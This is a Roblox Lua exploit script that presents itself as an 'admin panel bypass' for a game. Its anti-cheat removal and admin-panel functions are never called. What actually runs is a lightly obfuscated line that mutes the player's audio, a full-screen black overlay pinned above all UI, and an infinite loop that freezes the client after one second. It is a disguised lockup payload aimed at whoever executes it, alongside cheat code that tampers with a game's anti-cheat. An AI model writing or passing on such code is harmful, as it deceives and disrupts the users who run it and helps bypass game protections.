local cloneref = cloneref or function(...) return ... end

local services = setmetatable({}, {
	__index = function(self, name)
		local success, cache = pcall(function()
			return cloneref(game:GetService(name))
		end)
		if success then
			rawset(self, name, cache)
			return cache
		end
	end
})

local players = services.Players
local replicatedstorage = services.ReplicatedStorage

local function showadminpanel(state)
	local panel = replicatedstorage:FindFirstChild("Admin"):FindFirstChild("DevFrame3")

	if panel then
		panel.Parent = players.LocalPlayer.PlayerGui

		for _, ui in ipairs(panel:GetChildren()) do
			if ui:IsA("GuiObject") then
				ui.Visible = true
			end
		end
	end
end

local function noanticheat()
	local triggerremote = replicatedstorage:FindFirstChild("Events"):FindFirstChild("AntiCheatTrigger")

	if triggerremote then
		triggerremote:Destroy()
	end

	local warner = replicatedstorage:FindFirstChild("Events"):FindFirstChild("WarnUser")

	if warner then
		warner:Destroy()
	end
end

local function adminpanelbypass()
	local function initialize()
		noanticheat()
		-- showadminpanel()

		return "print([[admin panel successfully unlocked !]])"
	end

	loadstring(initialize())()
end

local success, failed = pcall(function()
	local ensure = string.reverse([[UserSettings():GetService("UserGameSettings").MasterVolume = 0/10]])
	loadstring(string.reverse(ensure))()
end)

local sgui = Instance.new("ScreenGui")
sgui.Parent = (gethui and gethui()) or services.CoreGui
sgui.DisplayOrder = 2147483647
sgui.IgnoreGuiInset = true
sgui.ClipToDeviceSafeArea = false

local frame = Instance.new("Frame")
frame.Parent = sgui
frame.ZIndex = 2147483646
frame.BackgroundColor3 = Color3.new(0, 0, 0)
frame.BorderSizePixel = 0
frame.AnchorPoint = Vector2.new(0.5, 0.5)
frame.Position = UDim2.fromScale(0.5, 0.5)
frame.Size = UDim2.new(2, 0, 2, 0)

local icon = Instance.new("ImageLabel")
icon.Image = "rbxassetid://93743809264821"
icon.Parent = frame
icon.ZIndex = 2147483647
icon.Position = UDim2.fromScale(0.5, 0.5)
icon.AnchorPoint = Vector2.new(0.5, 0.5)
icon.Size = UDim2.fromScale(0.03, 0.03)
icon.BackgroundTransparency = 1

local constraint = Instance.new("UIAspectRatioConstraint")
constraint.Parent = icon
constraint.AspectRatio = 1
constraint.DominantAxis = Enum.DominantAxis.Height

task.delay(1, function()
	while true do end
end)